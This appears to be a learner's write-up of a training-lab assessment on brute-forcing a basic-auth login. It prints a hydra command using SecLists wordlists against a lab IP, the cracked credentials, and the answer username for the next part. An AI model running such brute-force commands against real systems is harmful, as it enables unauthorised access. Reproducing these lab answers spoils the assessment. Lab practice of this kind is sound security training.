Skills Assessment Part 1

The first part of the skills assessment will require you to brute-force the target instance. Successfully finding the correct login will provide you with the username you will need to start Skills Assessment Part 2.

You might find the following wordlists helpful in this engagement: usernames.txt and passwords.txt

Question 1
What is the password for the basic auth login?

> hydra -L /home/checkmate/Downloads/SecLists/Usernames/top-usernames-shortlist.txt -P /home/checkmate/Downloads/SecLists/Passwords/Common-Credentials/2023-200_most_used_passwords.txt 154.57.164.67 http-get / -s 33170
[33170][http-get] host: 154.57.164.67   login: admin   password: Admin123

Answer : Admin123

Question 2
After successfully brute forcing the login, what is the username you have been given for the next part of the skills assessment?

after login with the  credentials in the question 1
answer: satwossh